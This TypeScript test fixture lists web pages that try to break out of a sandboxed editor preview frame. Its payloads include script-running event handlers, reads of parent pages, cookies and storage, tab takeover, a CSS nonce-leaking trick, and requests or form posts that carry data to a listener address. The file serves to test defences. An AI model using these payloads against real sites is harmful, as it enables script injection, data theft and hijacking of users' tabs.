/**
 * Pages that each try to get out of the closed frame. One that manages it
 * either posts words starting "OUT" to the page around it, or makes a request
 * that arrives at the listener (`to`).
 */
export type Attack = {
  id: string;
  name: string;
  mode: "typing" | "running" | "printing";
  html: (to: string) => string;
  /**
   * With the guards off, does a request arrive? It shows that the attack is
   * real, and that the listener would have heard it.
   */
  calls?: true;
};

const OUT = `const out = (how) => parent.parent.postMessage("OUT " + how, "*");
const stopped = (error) => parent.parent.postMessage("stopped: " + error.name, "*");`;
const js = (code: string) => `<script>${OUT}${code}</script>`;
/** Says OUT if this works, and what stopped it if it throws. */
const tries = (code: string) =>
  js(`try { ${code} } catch (error) { stopped(error) }`);

const running = (
  id: string,
  name: string,
  html: Attack["html"],
  calls?: true,
): Attack => ({ id, name, mode: "running", html, calls });

/** Every way a page can run something without being asked to. */
const SELF_STARTERS = `${js(`out("a script")`)}
<img src="x" onerror="parent.parent.postMessage('OUT onerror','*')">
<svg onload="parent.parent.postMessage('OUT onload','*')"></svg>
<input autofocus onfocus="parent.parent.postMessage('OUT onfocus','*')">
<details open ontoggle="parent.parent.postMessage('OUT ontoggle','*')"></details>
<iframe srcdoc="<script>parent.parent.parent.postMessage('OUT a frame','*')</script>"></iframe>
<a id="press" href="javascript:parent.parent.postMessage('OUT a link','*')" onclick="parent.parent.postMessage('OUT onclick','*')">Press me</a>`;

export const ATTACKS: readonly Attack[] = [
  // Reaching the page around it.
  running(
    "parent-page",
    "Read the page around it",
    () =>
      tries(`out(parent.document.title)`) +
      tries(`out(parent.parent.document.title)`) +
      tries(`out(top.document.title)`) +
      tries(`out(String(frameElement.id))`),
  ),
  running(
    "cookies",
    "Read the site's cookies and what it keeps",
    () =>
      // Some browsers refuse, and some say there are none.
      tries(
        `document.cookie = "planted=1"; if (document.cookie) out(document.cookie)`,
      ) +
      tries(`out(top.document.cookie)`) +
      tries(`out(localStorage.getItem("secret"))`) +
      tries(`out(sessionStorage.length)`) +
      tries(
        `const ask = indexedDB.open("x"); ask.onsuccess = () => out("a database")`,
      ),
  ),
  running(
    "take-over-tab",
    "Take over the whole tab",
    (to) =>
      tries(`top.location = "${to}top"`) +
      tries(`parent.location = "${to}parent"`) +
      `<a id="a" target="_top" href="${to}top-link"></a><a id="b" target="_parent" href="${to}parent-link"></a>
     <form id="f" target="_top" action="${to}top-form"></form>` +
      js(`a.click(); b.click(); f.submit()`),
  ),
  running("go-back", "Send the whole tab back a page", () =>
    js(`history.back(); history.go(-2)`),
  ),
  running(
    "go-back-from-frame",
    "Send the whole tab back from a frame of its own",
    () =>
      `<iframe srcdoc="<script>history.back()</script>"></iframe>` +
      js(
        `const frame = document.createElement("iframe"); frame.srcdoc = "<script>history.back()<\\/script>"; document.documentElement.append(frame)`,
      ),
  ),
  running(
    "new-window",
    "Open a window",
    (to) =>
      tries(`if (window.open("${to}window")) out("a window")`) +
      `<a id="a" target="_blank" href="${to}blank"></a>` +
      js(`a.click()`),
  ),
  running("send-html", "Send the editor HTML to show", () =>
    js(`const bad = "<img src=x onerror='document.title=1;window.hacked=1'>";
      for (const kind of ["form", "copy", "ready", "left", "printed", "?"])
        parent.parent.postMessage({ splatFrame: "guess", kind, words: bad }, "*");
      parent.parent.postMessage(bad, "*")`),
  ),
  running(
    "windows-of-its-own",
    "Open the print window, or a box that asks",
    () =>
      js(`addEventListener("beforeprint", () => out("printing"));
      const was = Date.now(); print(); alert(1); if (confirm("?")) out("a box");
      if (Date.now() - was > 200) out("a box that waits")`),
  ),
  running(
    "download",
    "Save a file on the computer",
    () =>
      `<a id="a" download="bad.txt"></a>` +
      js(`a.href = URL.createObjectURL(new Blob(["bad"])); a.click()`),
  ),

  // Reaching the network without leaving.
  running(
    "fetch",
    "Ask the network for something",
    (to) =>
      js(`fetch("${to}fetch", { mode: "no-cors" }).catch(() => {})`) +
      js(
        `const ask = new XMLHttpRequest(); ask.open("GET", "${to}xhr"); ask.send()`,
      ) +
      tries(`navigator.sendBeacon("${to}beacon", "x")`) +
      tries(`new EventSource("${to}events")`) +
      tries(`new WebSocket("${to}socket".replace("http", "ws"))`),
    true,
  ),
  running(
    "load-things",
    "Load pictures, styles, fonts, scripts and films",
    (to) =>
      `<img src="${to}img"><link rel="stylesheet" href="${to}css"><script src="${to}js"></script>
     <link rel="icon" href="${to}icon"><link rel="manifest" href="${to}manifest">
     <video src="${to}video" poster="${to}poster" preload="auto"></video><audio src="${to}audio" preload="auto"></audio>
     <object data="${to}object"></object><embed src="${to}embed"><svg><image href="${to}svg"/><use href="${to}use#a"/></svg>
     <style>@import "${to}import"; @font-face { font-family: f; src: url("${to}font") } p { font-family: f; background: url("${to}background") }</style><p>Words</p>`,
    true,
  ),
  running(
    "fetch-early",
    "Load something early",
    (to) =>
      `<link rel="prefetch" href="${to}prefetch"><link rel="preload" as="image" href="${to}preload"><link rel="modulepreload" href="${to}modulepreload">
     <script type="speculationrules">{"prefetch":[{"source":"list","urls":["${to}speculation"]}]}</script>`,
    true,
  ),
  running(
    "frame-in-frame",
    "Use a frame of its own",
    (to) =>
      `<iframe src="${to}frame"></iframe>
     <iframe srcdoc="<meta http-equiv='refresh' content='0;url=${to}frame-refresh'>"></iframe>
     <iframe srcdoc="<img src='${to}frame-img'><script>fetch('${to}frame-fetch')</script>"></iframe>`,
    true,
  ),
  running(
    "worker",
    "Use a worker of its own",
    (to) =>
      tries(
        `new Worker(URL.createObjectURL(new Blob(['fetch("${to}worker", {mode:"no-cors"})'])))`,
      ) + tries(`import("${to}module").catch(() => {})`),
    true,
  ),
  running(
    "data-worker",
    "Use a worker with its script in its address",
    (to) =>
      tries(
        `new Worker("data:text/javascript," + encodeURIComponent('fetch("${to}data-worker", {mode:"no-cors"})'))`,
      ),
    true,
  ),
  running(
    "base",
    "Move every address with a base tag",
    (to) =>
      `<base href="${to}"><img src="base-img"><a id="a" href="base-link"></a>` +
      js(`a.click()`),
    true,
  ),

  // Leaving, with something to tell on the end of the address.
  running(
    "go-away",
    "Go to another address",
    (to) => js(`location.href = "${to}location?told=this"`),
    true,
  ),
  running(
    "go-away-refresh",
    "Go away with a refresh tag",
    (to) => `<meta http-equiv="refresh" content="0;url=${to}refresh">`,
    true,
  ),
  running(
    "go-away-link",
    "Go away by pressing its own link",
    (to) =>
      `<a id="a" href="${to}link" ping="${to}ping"></a>` + js(`a.click()`),
    true,
  ),
  running("go-away-inside", "Go to a page made of data", (to) => {
    const page =
      `<script>parent.parent.postMessage("OUT a page of data","*");location="${to}data"</` +
      `script>`;
    return js(`const page = ${JSON.stringify(page).replaceAll("</", "<\\/")};
      try { location.href = "data:text/html," + encodeURIComponent(page) } catch (error) { stopped(error) }
      setTimeout(() => { location.href = URL.createObjectURL(new Blob([page], { type: "text/html" })) }, 100)`);
  }),
  running(
    "send-form",
    "Send a real form",
    (to) =>
      `<form id="f" action="${to}form"><input name="told" value="this"></form>
     <form id="g" method="post" action="${to}post"><button id="b">Go</button></form>` +
      js(
        `f.submit(); addEventListener("submit", (e) => e.stopImmediatePropagation(), true); b.click()`,
      ),
    true,
  ),

  // While the child types, and on paper, nothing of the page's runs.
  {
    id: "typing-scripts",
    name: "Run a script while typing",
    mode: "typing",
    html: () => SELF_STARTERS,
  },
  {
    id: "typing-refresh",
    name: "Go away while typing, with a refresh tag",
    mode: "typing",
    html: (to) => `<meta http-equiv="refresh" content="0;url=${to}typing">`,
    calls: true,
  },
  {
    id: "typing-code",
    name: "Read the helper's code from a style, while typing",
    mode: "typing",
    html: (to) =>
      `<style>${[..."abcdefghijklmnopqrstuvwxyz0123456789"].map((one) => `script[nonce^="${one}"] ~ * { background: url("${to}${one}") }`).join("")}</style><p>Words</p>`,
  },
  {
    id: "printing-scripts",
    name: "Run a script on the way to the printer",
    mode: "printing",
    html: () => SELF_STARTERS,
  },
  {
    id: "printing-loop",
    name: "Open the print window again and again",
    mode: "printing",
    html: () =>
      js(
        `addEventListener("beforeprint", () => out("printing")); for (let i = 0; i < 5; i++) print()`,
      ) + `<img src="x" onerror="print()"><body onload="print()">`,
  },
];
